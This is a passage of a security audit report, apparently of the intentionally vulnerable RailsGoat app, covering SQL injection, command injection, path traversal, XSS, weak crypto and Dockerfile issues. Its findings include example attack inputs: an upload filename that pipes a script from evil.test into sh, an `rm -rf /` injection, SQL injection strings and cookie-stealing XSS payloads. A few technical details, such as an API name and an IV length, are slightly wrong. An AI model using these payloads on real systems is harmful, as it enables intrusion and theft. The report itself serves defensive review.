      if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
        user.password = params[:user][:password]
      end
      message = true if user.save!
```
- **Explanation**: The target record is taken entirely from the request (`params[:user][:id]`) and is never compared against `current_user`. There is no ownership/admin check anywhere in the action (the redirect on line 38 even uses `current_user.id`, showing the developer knew the real user, yet authorized a different one). Any logged-in user can issue `PATCH/PUT /users/:id` with an arbitrary `user[id]` and overwrite that victim's email and set a new password, achieving full account takeover — including of administrators. Impact: complete loss of confidentiality/integrity of all accounts.

### [HIGH] Privilege Escalation Through `:admin` in Permitted Parameters
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
  # unpermitted attributes are ignored in production
  def user_params_without_password
    params.require(:user).permit(:email, :admin, :first_name, :last_name)
  end
```
- **Explanation**: `admin` is a privileged/authorization attribute but is explicitly mass-assignable. Any user who reaches `update` can submit `user[admin]=true` and promote themselves (or, combined with the missing ownership check above, any chosen account) to administrator. The comment reveals the author believed this list was safely scoped, but scoping keys is not the same as excluding authorization flags. Authorization columns must never appear in a permit list for self-service updates.

### [HIGH] SQL Injection in User Lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
    user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw `params[:user][:id]` value is interpolated directly into the SQL string before being handed to the query builder, so it is not parameterized or quoted safely. An attacker controls the fragment: sending `user[id]=' OR '1'='1` makes the query match the first user in the table (typically the lowest id, often the first/admin account), which is then updated with attacker-chosen email/password — a deterministic account takeover. More generally, injected boolean/time-based payloads (`1 AND SLEEP(5)`, `1 AND (SELECT ...)`) allow extraction of arbitrary database contents (users, password hashes, secrets) from an authenticated request. Correct form: `User.find_by(id: params[:user][:id])` (plus the ownership check described above).

## app/controllers/work_info_controller.rb

### [MEDIUM] Broken Object-Level Authorization (IDOR) on `user_id`
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
  def index
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
  end
```
- **Explanation**: The action loads an arbitrary `User` record straight from the attacker-controlled `params[:user_id]` and then renders the implicit `work_info/index` view for it. The only checks performed are *existence* and *role* (`@user.admin`) — there is no check that the requesting principal is `@user` themselves (e.g. `before_action :authenticate_user!` plus `redirect_to ... unless current_user == @user`), nor any scope restriction such as `current_user.work_infos`. Because sequential integer IDs are trivially enumerable, any visitor (or any low-privileged authenticated user, if a global login filter happens to exist in `ApplicationController`) can walk `?user_id=1,2,3,…` and harvest the work/employment information of every non-admin account. The impact is disclosure of sensitive PII/employment data for the whole user base; the `@user.admin` guard shows the author was aware of object-level restrictions yet applied them to the wrong attribute (the *viewer's* target's role instead of the *requester's* right to view the object).

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via Uploaded Filename in Backup Copy
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
    def self.make_backup(file, data_path, full_file_name)
      if File.exist?(full_file_name)
        silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
      end
    end
```
- **Explanation**: The shell form of `system` (a single interpolated String) is used, so the string is handed to `/bin/sh`. `file.original_filename` is fully attacker-controlled (multipart upload filename) and `full_file_name` is derived from it as well. Uploading a file named e.g. `x; curl http://evil.test/shell.sh | sh #` (or `$(id)`, backticks, `&& ...`) causes arbitrary commands to run with the privileges of the Rails/ application server process. Because the command is built from the same tainted value that was just written to disk, the attacker can also inject after a valid-looking path (`a.txt; rm -rf /`). This yields full remote code execution and data exfiltration; the `silence_streams(STDERR)` wrapper only hides the noise, not the execution.

### [CRITICAL] Path Traversal / Arbitrary File Write via Unsanitized `original_filename`
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
    def self.save(file, backup = false)
      data_path = Rails.root.join("public", "data")
      full_file_name = "#{data_path}/#{file.original_filename}"
      f = File.open(full_file_name, "wb+")
      f.write file.read
      f.close
```
- **Explanation**: `file.original_filename` (the raw client-supplied filename from the multipart part, which in Rack/multipart implementations may contain directory components) is concatenated into the destination path with no `File.basename`, no `File.expand_path`/`Pathname.cleanpath` containment check against `data_path`. An uploader can supply `../../../../config/initializers/evil.rb`, `../../../app/views/layouts/application.html.erb`, or `../../config/database.yml` and have the server write arbitrary bytes to that location, since `File.open(..., "wb+")` creates/overwrites the file. Overwriting an initializer or a boot-time loaded file gives remote code execution; overwriting view/layout templates gives persistent stored XSS or defacement; overwriting `config/database.yml` or `.env`-style files enables credential/DB takeover. The same tainted name is then reused in the shell command (see the command-injection finding), so the traversal payload doubles as the injection payload. Additionally, no content-type/extension allow-list is enforced, so any file type (including executables or `.html` served from `public/`) can be placed inside the web root.

## app/models/user.rb

### [CRITICAL] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327
- **Evidence**:
```
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as a single round of unsalted MD5. MD5 is fast and broken, and because there is no per-user salt, identical passwords produce identical digests, so the entire user table can be cracked with a single GPU rainbow/brute-force table (a single 256-bit brute force covers millions of 6–40 char passwords, and the 6-character minimum makes this trivial). Once the DB is leaked (SQL injection, backup exposure, read-only DB user), every user's plaintext password is recovered, enabling account takeover and credential-reuse attacks against other systems. Use `has_secure_password` (bcrypt/argon2) instead.

### [CRITICAL] Authentication token deterministically derived from the user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end

      self.save!
    end
```
- **Explanation**: The `auth_token` is not random at all — it is a (deterministic) encryption of the primary key, i.e. a pure function of `self.id`. Consequences: (1) any attacker who obtains one token or the encryption key can compute tokens for every other user (id 1 → admin, etc.), giving full account takeover via the token-authenticated endpoint; (2) tokens are predictable/enumerable by iterating ids when the cipher is ECB/deterministic; (3) the token is generated once `after_create` and never rotated, so it cannot be invalidated on password change or logout and remains valid forever (no expiry). Sessions/API tokens must come from `SecureRandom.urlsafe_base64(32)` (or a signed, expiring token) stored hashed.

### [HIGH] Non-constant-time credential comparison and weak authenticate flow
- **File**: `app/models/user.rb:41`
- **CWE**: CWE-208
- **Evidence**:
```
    def self.authenticate(email, password)
      auth = nil
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
      return auth
    end
```
- **Explanation**: The stored digest and the computed digest are compared with `String#==`, which returns on the first differing byte; combined with the unthrottled lookup this exposes an observable timing/branch oracle for the hash value in addition to the far worse offline-cracking risk from MD5. Use a constant-time comparison (`ActiveSecurityUtils.secure_compare`) on a proper KDF (bcrypt/argon2), and perform a dummy hash for unknown users to equalise timing.

### [MEDIUM] User enumeration through distinguishable authentication errors echoing input
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
      raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: The two failure paths raise different messages ("{email} doesn't exist!" vs "Incorrect Password!"). An attacker can iterate a list of addresses (or a leaked email corpus) and reliably determine which accounts are registered, which is the first step for targeted phishing/credential stuffing. The attacker-controlled `email` is also interpolated into the exception string, so if this message is rendered in a view, logged, or surfaced in an API error it can be used for response splitting/log injection (and reflected XSS if rendered unescaped). Raise a single generic "Invalid email or password" error without interpolating user input.

### [MEDIUM] Password presence validation is unreachable (`if: :password`)
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-287
- **Evidence**:
```
   validates :password, presence: true,
                        confirmation: true,
                        length: {within: 6..40},
                        on: :create,
                        if: :password
```
- **Explanation**: The `if: :password` guard means the whole validation set (including `presence: true`) is skipped whenever the password attribute is `nil`/blank-as-nil, so `User.create!(email: ..., password: nil)` persists successfully. This creates accounts with no usable credential: `authenticate` then either raises a raw `Digest::MD5.hexdigest(nil)` TypeError (500 error / DoS on the login path) or, depending on how the controller handles it, lets a caller log in as that account without knowing a password. The guard defeats the intent of the validation — password strength/presence must be enforced unconditionally on `:create`.

### [LOW] Email uniqueness enforced only at application level (TOCTOU)
- **File**: `app/models/user.rb:12`
- **CWE**: CWE-362
- **Evidence**:
```
   validates_uniqueness_of :email
```
- **Explanation**: `validates_uniqueness_of` performs a SELECT and then INSERTs, so two concurrent registration requests (or a mass-registration script) can both pass validation and create duplicate accounts for the same address; there is no unique index backing it. Duplicate accounts break the `find_by_email` lookup used in `authenticate`, which then silently authenticates against an arbitrary one of them (wrong `retirement`/`pay`/`work_info` records returned, and unpredictable auth results). Add a `UNIQUE` index on `users.email` and rescue the uniqueness violation.

## app/models/work_info.rb

### [HIGH] Cleartext storage of SSN — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
  #before_save :encrypt_ssn
```
- **Explanation**: The only code path that encrypts the SSN (`encrypt_ssn`) is registered as a `before_save` callback that has been commented out. Every `WorkInfo` record is therefore persisted with the `SSN` column populated in plaintext, and `encrypted_ssn` stays `nil`. Any database dump, read-only replica, backup/snapshot, log of a migration, or SQL-injection/read-only-report leak now exposes full Social Security numbers for every user. Note the mismatch with `decrypt_ssn`, which reads `encrypted_ssn`, so `last_four` also raises (`NoMethodError` on `nil`), which will surface in error pages/stack traces. Re-enable the callback (and add a data migration to encrypt existing rows and null out `SSN`).

### [MEDIUM] Unauthenticated AES-256-CBC encryption of SSN (no integrity/AEAD)
- **File**: `app/models/work_info.rb:39`
- **CWE**: CWE-353
- **Evidence**:
```
    def cipher_type
      "aes-256-cbc"
    end
```
- **Explanation**: The SSN is encrypted with raw CBC and no HMAC/AEAD (no encrypt-then-MAC, no GCM). CBC ciphertext is malleable: an attacker who can write to the `encrypted_ssn` column (e.g. via a SQL write primitive, an admin/import endpoint, or a compromised replica restore) can flip bits to alter the decrypted plaintext, and CBC decryption failure behaviour (`OpenSSL::Cipher::CipherError` on bad padding, plus the distinct `"Key Missing"` / `"No IV for this User"` exceptions raised from `key`/`iv`) provides distinguishable responses that can be used as a padding oracle to recover plaintext byte-by-byte. Use `aes-256-gcm` (or encrypt-then-MAC) and handle decryption failures uniformly.

### [MEDIUM] Static, application-wide encryption key and persistent per-record IV
- **File**: `app/models/work_info.rb:29`
- **CWE**: CWE-329
- **Evidence**:
```
    def key
      raise "Key Missing" unless KEY.present?
      KEY
    end

    def iv
      raise "No IV for this User" unless self.key_management.try(:iv).present?
      self.key_management.iv
    end
```
- **Explanation**: A single global `KEY` constant is used to encrypt every user's SSN (`aes.key = key[0..31]` in both `encrypt_ssn` and `decrypt_ssn`), and the IV is read from the persisted `key_management` row rather than being freshly random per encryption. Consequently (a) compromise of one value/one environment variable decrypts every user's SSN — there is no per-user key separation and no key rotation story, and (b) re-encrypting the same user's SSN with the same stored IV is deterministic, so equal plaintexts yield equal ciphertexts and an attacker with read access to the table can correlate/verify SSN guesses for a given row. Derive a per-record key (KDF with a per-record salt/nonce), generate a fresh random IV on each encryption, and store it alongside the ciphertext.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-supplied name

- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
                  <!--
                  VULNERABILITY: XSS via html_safe
                  I'm going to use HTML safe because we had some weird stuff
                  going on with funny chars and jquery, plus it says safe so I'm guessing
                  nothing bad will happen
                  -->
                  <span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is attacker-controllable data (supplied at signup / account settings, with no server-side sanitization) and it is explicitly marked as HTML-safe, which disables Rails' automatic escaping in the view. Any markup/JS in the name is therefore rendered raw into the shared header partial, which is included on **every** page of the authenticated application. An attacker registers an account (or, in a multi-user/multi-tenant deployment, sets a name that another user later views) with a payload such as `<img src=x onerror="fetch('https://evil/'+document.cookie)">` or `<script>`-equivalent event-handler markup. When the victim logs in, the payload executes in the victim's origin, enabling session-cookie/CSRF-token theft, full account takeover, state-changing requests as the victim (password change, fund/user manipulation), and defacement/phishing inside the trusted app UI. The fix is to remove `html_safe` and let Rails escape the value (`<%= current_user.first_name %>`).

## app/views/sessions/new.html.erb

### [HIGH] DOM-based Cross-Site Scripting via URL hash written with `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
    try {
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
      }
    } catch(err) {
```
- **Explanation**: The inline script reads `location.hash`, URL-decodes the part after `=` and concatenates it verbatim into an HTML string that is injected into the page with `document.write()`. No sanitisation, encoding, or safe DOM API (`textContent`) is used, so any attacker-supplied HTML/JS in the fragment executes in the victim's origin. An attacker only needs to lure a user to a link such as:

  `https://target/sessions/new#msg=<img src=x onerror=fetch('//evil/'+document.cookie)>`

  Because the payload lives in the URL fragment it is never sent to the server, so it bypasses server-side input validation and Web Application Firewalls. Since this is the login page, exploitation is fully unauthenticated and the script runs with the privileges of a user about to enter credentials, enabling credential/CSRF-token theft, session hijacking, keylogging of the `#password` field, forced form submissions to an attacker host, or full account takeover via same-origin requests. Note also that the whole hash is used, so the "alert" is a trivially reachable sink for any visitor of the page.

## config/initializers/constants.rb

### [HIGH] Hardcoded Cryptographic Salt for Access Token Derivation
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive/tokenize access tokens is a literal committed to the repository. Anyone with read access to the source (developers, a leaked repo, a `.git` exposure, a CI log, or a public/open-source fork) knows the exact value the application uses. Because a salt is supposed to be unique and secret so that precomputed tables and rainbow tables are useless, a fixed known salt lets an attacker take a database dump of stored token digests (or any hashes derived with this salt) and crack them offline with a precomputed GPU/ASIC dictionary restricted to this salt. It also means every deployment/environment shares the same salt, so a compromise of one environment compromises tokens everywhere. Rotation is impossible without a code change and full re-deployment. The salt should instead be generated per-record/per-deployment from a secret source (`SecureRandom`), or the secret should come from environment/secret-manager (`ENV["ACCESS_TOKEN_SALT"]`, Rails credentials) with a fail-fast check in production.

### [MEDIUM] Static, Reused Initialization Vector
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329 (Generation of Predictable IV with CBC Mode) / CWE-798
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: This is a fixed, hard-coded initialization vector (32 ASCII chars ⇒ likely a 128/256-bit block-sized IV) used for encrypted data across every record and every environment. An IV must be unpredictable and never reused with the same key. With a constant IV:
  - Identical plaintexts produce identical ciphertexts, leaking equality and structure (the classic "deterministic CBC" pattern/ECB-like leak — e.g., identical account numbers, roles, or user IDs become visually detectable across rows).
  - The attacker gains a stable CBC oracle: repeated encryption under the same IV enables classic IV-reuse attacks (bit-flipping/plaintext manipulation across messages, and precomputation of chaining values that speeds up chosen-plaintext and padding-related analysis).
  - Since the value is in the repository, the attacker fully knows the CBC chaining state, removing any uncertainty needed for these attacks and making offline decryption trials trivial once the key is guessed.

  The IV should be generated per encryption with `OpenSSL::Random.random_bytes(cipher.key_len / 8)` (or `SecureRandom.random_bytes`) and prepended to the ciphertext so it is transmitted/stored alongside it.

## config/initializers/key.rb

### [HIGH] Hard-coded Cryptographic Key
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: The application's key material is embedded verbatim in the source tree as the constant `KEY`. Anyone with read access to the repository (developers, CI logs, a leaked `.git`, or a public fork) recovers the exact value with no need to compromise the running system. Because the same value is used in every non-production deployment, an attacker can:
  - forge/verify anything protected by this key (HMACs, signed payloads, encrypted tokens) offline, since the algorithm and key are both known;
  - replay or tamper with data protected by it, producing signatures that the server will accept;
  - decrypt data that was encrypted with it.
  
  Note also that in the `Rails.env.production?` branch the key is never assigned at all, so the initializer provides no secret in production while the fallback silently supplies a world-known one for staging/dev environments that are frequently Internet-reachable — meaning real deployments of this code path may be running with this published key. Rotate the value and load it at boot from an external secret source (e.g. `ENV.fetch("APP_KEY")`, Rails encrypted credentials, or a KMS/Vault), and invalidate all data/tokens previously protected by the exposed key.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie set without the HttpOnly flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
   4  Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The Rails session identifier is stored in the `_railsgoat_session` cookie, and the store is explicitly configured with `httponly: false`. This removes the browser's protection that prevents JavaScript from reading the cookie. Any XSS flaw anywhere in the application (including in third-party/embedded scripts loaded on the page, or via a `javascript:` injection point) can then exfiltrate the session cookie with `document.cookie` and send it to an attacker-controlled host. The attacker simply replays the stolen cookie in their own browser and fully hijacks the victim's authenticated session — bypassing password and, if used, 2FA controls. The HttpOnly flag must remain enabled (the Rails default) so the session ID is only ever transmitted by the browser itself. Additionally, the option should include `secure: true` (and an appropriate `same_site`) so the session cookie is never sent over plaintext HTTP.

## openshift-configs/Dockerfile

### [HIGH] End-of-life Ruby base image with known CVEs
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 was released in December 2019 and Ruby 2.6 reached end-of-life in March 2022; no security patches are produced for it. The image ships an unpatched interpreter, OpenSSL and libyaml from that era (numerous published CVEs in `rexml`, `webrick`, `openssl`, `URI`, HTTP/2 and multipart parsers). Because the tag is a mutable floating tag with no digest pin (`ruby:2.6.5@sha256:...`), the build is neither auditable nor reproducible, and every deployment inherits whatever the tag resolves to at build time. Any attacker reaching a parser-level flaw in the runtime gets RCE/DoS against the application.

### [MEDIUM] Entire build context copied into image (secret / VCS metadata leakage)
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: The whole repository context is copied into a persistent image layer with no `.dockerignore` filtering. Whatever sits in the build directory — `.git` history, `.env` / `config/database.yml` credentials, `config/master.key`, TLS keys, local dumps, CI tokens — is permanently baked into an immutable layer. Anyone who can pull the image (`docker save`, `skopeo`, registry access, a compromised registry) can extract those files with `docker history`/layer extraction, and removing them in a later `RUN` does not help because the earlier layer still contains them. Additionally, `ADD` (vs `COPY`) performs automatic tar extraction and remote-URL fetching, which widens the input surface.

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: There is no `USER` instruction anywhere in the file, so the image's default runtime user is `root` (uid 0). Any code-execution bug in the application — deserialization, template injection, a malicious gem, an RCE in the old Ruby runtime — yields a root shell inside the container. That defeats container isolation assumptions, makes kernel/privilege-escalation exploits far more attractive, and (if the pod ever runs with a permissive SCC or `allowPrivilegeEscalation`) increases the blast radius. The `chgrp 0` / `g+rwX` block shows the image is designed for OpenShift's arbitrary-UID model, but the intent is never completed by dropping privileges.

### [MEDIUM] Group-writable application source enables code tampering and persistence
- **File**: `openshift-configs/Dockerfile:9`
- **CWE**: CWE-732 (Incorrect Permission Assignment for Critical Resource)
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: This grants read/write to the GID 0 (root) group over the *entire* application tree, including the Ruby source, `config/`, `Gemfile` and `config/initializers`. On OpenShift the container process is launched with an arbitrary UID that belongs to root group 0, so the running application can rewrite its own code. Any file-write or RCE primitive (upload endpoint, path traversal in a static file handler, SSRF-to-file, a compromised gem) becomes permanent code execution: the attacker patches an initializer or controller and survives restarts, since the writable layer is retained for the pod lifetime and the tampering is invisible to read-only integrity checks. Application code should be read-only (e.g. `chmod -R g+rwX` limited to writable runtime directories such as `log/`, `tmp/`, `public/assets`).

### [LOW] Unpinned OS packages installed at build time
- **File**: `openshift-configs/Dockerfile:2`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: `nodejs` (and the transitive dependency tree of `build-essential`/`libpq-dev`) is installed unpinned and unpinned-version from whatever the Debian snapshot served at build time, so builds are non-reproducible and cannot be verified against a known-good set of package versions; known-vulnerable versions can be silently pulled in. The package lists and `.deb` archives are also never cleaned (`rm -rf /var/lib/apt/lists/*`, `--no-install-recommends`), permanently bloating every layer with content the runtime never uses and expanding the attack surface of the final image.
